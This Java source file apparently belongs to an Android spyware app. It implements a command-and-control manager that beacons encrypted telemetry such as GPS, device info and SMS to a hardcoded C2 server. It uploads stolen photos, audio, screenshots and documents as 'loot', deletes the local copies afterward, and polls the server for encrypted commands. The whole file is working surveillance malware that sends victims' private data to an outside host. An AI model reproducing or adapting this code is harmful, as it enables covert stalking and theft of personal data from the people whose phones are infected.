package com.spyapp.crypto;

import android.content.Context;
import android.util.Log;
import org.json.JSONObject;
import java.io.File;
import java.util.concurrent.TimeUnit;
import okhttp3.*;

/**
 * Command & Control communication manager
 * Handles encrypted beaconing, command polling, and file exfiltration
 */
public class C2Manager {
    
    private static final String TAG = "C2Manager";
    
    // C2 Server Configuration
    private static final String C2_BASE_URL = "http://10.209.21.146:5051";
    private static final String GATE_ENDPOINT = C2_BASE_URL + "/gate";
    private static final String COMMAND_ENDPOINT = C2_BASE_URL + "/command";
    
    private final Context context;
    private final CryptoManager cryptoManager;
    private final OkHttpClient httpClient;
    private final String deviceId;
    
    public C2Manager(Context context) {
        this.context = context.getApplicationContext();
        this.cryptoManager = new CryptoManager();
        this.deviceId = getDeviceId();
        
        // Configure HTTP client with timeouts
        this.httpClient = new OkHttpClient.Builder()
                .connectTimeout(30, TimeUnit.SECONDS)
                .writeTimeout(60, TimeUnit.SECONDS)
                .readTimeout(30, TimeUnit.SECONDS)
                .build();
    }
    
    /**
     * Sends encrypted JSON telemetry beacon to C2 server
     * @param telemetryType Type of telemetry (gps, deviceinfo, sms, etc.)
     * @param jsonData JSON object containing telemetry data
     * @return true if successfully transmitted
     */
    public boolean sendTelemetry(String telemetryType, JSONObject jsonData) {
        try {
            // Add metadata
            jsonData.put("device_id", deviceId);
            jsonData.put("type", telemetryType);
            jsonData.put("timestamp", System.currentTimeMillis());
            
            // Encrypt payload
            String encryptedPayload = cryptoManager.encrypt(jsonData.toString());
            
            // Build HTTP request
            RequestBody body = RequestBody.create(
                encryptedPayload,
                MediaType.parse("text/plain")
            );
            
            Request request = new Request.Builder()
                    .url(GATE_ENDPOINT)
                    .post(body)
                    .addHeader("X-Device-ID", deviceId)
                    .build();
            
            // Execute synchronously
            Response response = httpClient.newCall(request).execute();
            boolean success = response.isSuccessful();
            response.close();
            
            if (success) {
                Log.d(TAG, "Telemetry sent: " + telemetryType);
            } else {
                Log.e(TAG, "C2 rejected telemetry: " + response.code());
            }
            
            return success;
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to send telemetry: " + telemetryType, e);
            return false;
        }
    }
    
    /**
     * Uploads binary file (photo, audio, document) to C2 server
     * @param file File to upload
     * @param category Loot category (photos, audio, screenshots, files)
     * @return true if successfully uploaded
     */
    public boolean uploadFile(File file, String category) {
        try {
            if (!file.exists() || !file.canRead()) {
                Log.e(TAG, "File not accessible: " + file.getPath());
                return false;
            }
            
            // Build multipart request
            RequestBody fileBody = RequestBody.create(
                file,
                MediaType.parse("application/octet-stream")
            );
            
            RequestBody requestBody = new MultipartBody.Builder()
                    .setType(MultipartBody.FORM)
                    .addFormDataPart("file", file.getName(), fileBody)
                    .addFormDataPart("device_id", deviceId)
                    .addFormDataPart("category", category)
                    .addFormDataPart("timestamp", String.valueOf(System.currentTimeMillis()))
                    .build();
            
            Request request = new Request.Builder()
                    .url(GATE_ENDPOINT)
                    .post(requestBody)
                    .addHeader("X-Device-ID", deviceId)
                    .build();
            
            Response response = httpClient.newCall(request).execute();
            boolean success = response.isSuccessful();
            response.close();
            
            if (success) {
                Log.d(TAG, "File uploaded: " + file.getName());
                // Optionally delete file after successful upload
                file.delete();
            } else {
                Log.e(TAG, "C2 rejected file: " + response.code());
            }
            
            return success;
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to upload file: " + file.getName(), e);
            return false;
        }
    }
    
    /**
     * Polls C2 server for pending commands
     * @return JSONObject containing command or null if no commands
     */
    public JSONObject pollCommands() {
        try {
            Request request = new Request.Builder()
                    .url(COMMAND_ENDPOINT + "?device_id=" + deviceId)
                    .get()
                    .build();
            
            Response response = httpClient.newCall(request).execute();
            if (response.isSuccessful() && response.body() != null) {
                String encryptedResponse = response.body().string();
                response.close();
                
                // Decrypt command
                String decryptedJson = cryptoManager.decryptToString(encryptedResponse);
                return new JSONObject(decryptedJson);
            }
            
            response.close();
            return null;
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to poll commands", e);
            return null;
        }
    }
    
    /**
     * Generates unique device identifier
     * @return Device ID string
     */
    private String getDeviceId() {
        return android.provider.Settings.Secure.getString(
            context.getContentResolver(),
            android.provider.Settings.Secure.ANDROID_ID
        );
    }
    
    /**
     * Tests connectivity to C2 server
     * @return true if C2 is reachable
     */
    public boolean testConnection() {
        try {
            Request request = new Request.Builder()
                    .url(C2_BASE_URL + "/health")
                    .get()
                    .build();
            
            Response response = httpClient.newCall(request).execute();
            boolean success = response.isSuccessful();
            response.close();
            return success;
            
        } catch (Exception e) {
            Log.e(TAG, "C2 server unreachable", e);
            return false;
        }
    }
}
